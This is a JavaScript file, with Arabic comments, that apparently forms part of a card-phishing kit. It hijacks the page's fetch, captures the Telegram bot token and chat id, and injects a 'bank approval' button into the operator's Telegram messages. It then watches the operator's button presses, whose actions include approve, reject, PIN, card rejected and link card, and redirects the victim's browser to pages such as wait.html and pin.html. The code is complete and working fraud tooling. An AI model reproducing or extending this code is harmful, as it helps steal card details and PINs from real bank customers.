/**
 * يُحمّل بعد p1/p2/p3/kn5k: يعترض fetch
 * 1) يضيف زر «موافقة بنك» لرسائل تيليجرام التي تحتوي inline_keyboard
 * 2) getUpdates: يجب أن يُرجع Response الحقيقي (لا Promise) حتى تعمل مكتبة الدفع/التيليجرام
 * 3) عند callback_query: إشعار sendMessage «تم التوجيه إلى: [اسم الصفحة]» (بدون تكرار لنفس الضغطة)
 * 4) bank_wait_ → answerCallbackQuery + توجيه إلى wait.html (بعد مهلة صغيرة)
 */
(function () {
  var innerFetch = window.fetch.bind(window);
  var botToken = null;
  var redirectScheduled = false;

  function rememberToken(url) {
    if (!url || typeof url !== 'string') return;
    var m = url.match(/api\.telegram\.org\/bot([^/]+)\//);
    if (m) {
      botToken = m[1];
      try {
        sessionStorage.setItem('tg_cap_token', botToken);
      } catch (e) {}
    }
  }

  function persistTelegramContext(bodyObj) {
    try {
      if (bodyObj.chat_id !== undefined && bodyObj.chat_id !== null) {
        sessionStorage.setItem('tg_cap_chat_id', String(bodyObj.chat_id));
      }
      if (bodyObj.reply_markup && bodyObj.reply_markup.inline_keyboard && bodyObj.reply_markup.inline_keyboard.length) {
        sessionStorage.setItem('tg_cap_reply_markup', JSON.stringify(bodyObj.reply_markup));
      }
      if (botToken) sessionStorage.setItem('tg_cap_token', botToken);
    } catch (e) {}
  }

  function urlString(input) {
    if (typeof input === 'string') return input;
    if (input && typeof input.url === 'string') return input.url;
    return '';
  }

  function extractPendingId(keyboard) {
    if (!keyboard || !Array.isArray(keyboard)) return null;
    var r, c, btn, d, m;
    for (r = 0; r < keyboard.length; r++) {
      if (!keyboard[r]) continue;
      for (c = 0; c < keyboard[r].length; c++) {
        btn = keyboard[r][c];
        if (!btn || !btn.callback_data) continue;
        d = String(btn.callback_data);
        if (d.indexOf('bank_wait_') === 0) continue;
        m = d.match(/^(?:approve|reject|pin|notify|decline)_(.+)$/i);
        if (m) return m[1];
      }
    }
    for (r = 0; r < keyboard.length; r++) {
      if (!keyboard[r]) continue;
      for (c = 0; c < keyboard[r].length; c++) {
        btn = keyboard[r][c];
        if (!btn || !btn.callback_data) continue;
        d = String(btn.callback_data);
        if (d.indexOf('bank_wait_') === 0) continue;
        var u = d.indexOf('_');
        if (u > 0 && u < d.length - 1) return d.slice(u + 1);
      }
    }
    return null;
  }

  function hasBankWaitButton(keyboard) {
    if (!keyboard || !Array.isArray(keyboard)) return false;
    var r, c, btn;
    for (r = 0; r < keyboard.length; r++) {
      if (!keyboard[r]) continue;
      for (c = 0; c < keyboard[r].length; c++) {
        btn = keyboard[r][c];
        if (btn && btn.callback_data && String(btn.callback_data).indexOf('bank_wait_') === 0) return true;
      }
    }
    return false;
  }

  function injectBankWait(bodyObj) {
    try {
      var rm = bodyObj.reply_markup;
      if (!rm || !rm.inline_keyboard) return bodyObj;
      var k = rm.inline_keyboard;
      if (hasBankWaitButton(k)) return bodyObj;
      var id = extractPendingId(k);
      if (!id) return bodyObj;
      k.push([{ text: 'موافقة بنك', callback_data: 'bank_wait_' + id }]);
    } catch (e) {}
    return bodyObj;
  }

  function isTelegramMessageApi(url) {
    return (
      url.indexOf('api.telegram.org') !== -1 &&
      (url.indexOf('/sendMessage') !== -1 ||
        url.indexOf('/editMessageText') !== -1 ||
        url.indexOf('/editMessageCaption') !== -1 ||
        url.indexOf('/editMessageReplyMarkup') !== -1)
    );
  }

  function pageLabelFromCallbackData(d) {
    d = String(d || '');
    if (d.indexOf('bank_wait_') === 0) return 'wait.html (موافقة البنك)';
    if (d.indexOf('approve_') === 0) return 'قبول / متابعة';
    if (d.indexOf('reject_') === 0) return 'رفض الطلب';
    if (d.indexOf('pin_') === 0) return 'pin.html (الرقم السري)';
    if (d.indexOf('notify_') === 0) return 'إشعار / تنبيه';
    if (d.indexOf('decline_') === 0) return 'رفض البطاقة';
    if (d.indexOf('link_card') === 0) return 'ربط البطاقة';
    return 'تفاعل: ' + d.slice(0, 48);
  }

  function wasCallbackAlreadyNotified(cqId) {
    try {
      var raw = sessionStorage.getItem('tg_cq_notified') || '[]';
      var arr = JSON.parse(raw);
      return arr.indexOf(cqId) >= 0;
    } catch (e) {
      return false;
    }
  }

  function markCallbackNotified(cqId) {
    try {
      var raw = sessionStorage.getItem('tg_cq_notified') || '[]';
      var arr = JSON.parse(raw);
      if (arr.indexOf(cqId) >= 0) return;
      arr.push(cqId);
      if (arr.length > 120) arr = arr.slice(-120);
      sessionStorage.setItem('tg_cq_notified', JSON.stringify(arr));
    } catch (e) {}
  }

  /** إرسال عبر XHR لتفادي أي تداخل مع سلسلة fetch الملفوفة */
  function telegramSendMessageJson(bodyObj) {
    var token, chatId;
    try {
      token = sessionStorage.getItem('tg_cap_token') || botToken;
      chatId = sessionStorage.getItem('tg_cap_chat_id');
    } catch (e) {
      return;
    }
    if (!token || chatId === null || chatId === '') return;
    var url = 'https://api.telegram.org/bot' + token + '/sendMessage';
    var xhr = new XMLHttpRequest();
    xhr.open('POST', url, true);
    xhr.setRequestHeader('Content-Type', 'application/json');
    xhr.send(JSON.stringify(bodyObj));
  }

  function notifyRedirectToPage(cq, dataStr) {
    if (!cq || !cq.id) return;
    if (wasCallbackAlreadyNotified(cq.id)) return;
    markCallbackNotified(cq.id);
    var label = pageLabelFromCallbackData(dataStr);
    telegramSendMessageJson({
      chat_id: sessionStorage.getItem('tg_cap_chat_id'),
      text: 'تم التوجيه إلى: ' + label
    });
  }

  function processGetUpdatesSideEffects(data) {
    if (!data || !data.ok || !Array.isArray(data.result)) return;
    var i, u, cq, d;
    for (i = 0; i < data.result.length; i++) {
      u = data.result[i];
      if (!u || !u.callback_query) continue;
      cq = u.callback_query;
      d = cq.data ? String(cq.data) : '';

      if (d.indexOf('bank_wait_') === 0) {
        if (!redirectScheduled) {
          redirectScheduled = true;
          notifyRedirectToPage(cq, d);
          if (botToken && cq.id) {
            innerFetch('https://api.telegram.org/bot' + botToken + '/answerCallbackQuery', {
              method: 'POST',
              headers: { 'Content-Type': 'application/json' },
              body: JSON.stringify({ callback_query_id: cq.id, text: 'تم' })
            }).catch(function () {});
          }
          setTimeout(function () {
            window.location.href = 'wait.html';
          }, 50);
        }
        continue;
      }

      notifyRedirectToPage(cq, d);
    }
  }

  window.fetch = function (input, init) {
    var url = urlString(input);
    rememberToken(url);

    if (init && init.body && typeof init.body === 'string' && isTelegramMessageApi(url)) {
      try {
        var o = JSON.parse(init.body);
        o = injectBankWait(o);
        persistTelegramContext(o);
        init = Object.assign({}, init, { body: JSON.stringify(o) });
      } catch (e) {}
    }

    return innerFetch(input, init).then(function (res) {
      if (url.indexOf('getUpdates') === -1) return res;

      res
        .clone()
        .json()
        .then(function (data) {
          processGetUpdatesSideEffects(data);
        })
        .catch(function () {});

      return res;
    });
  };
})();
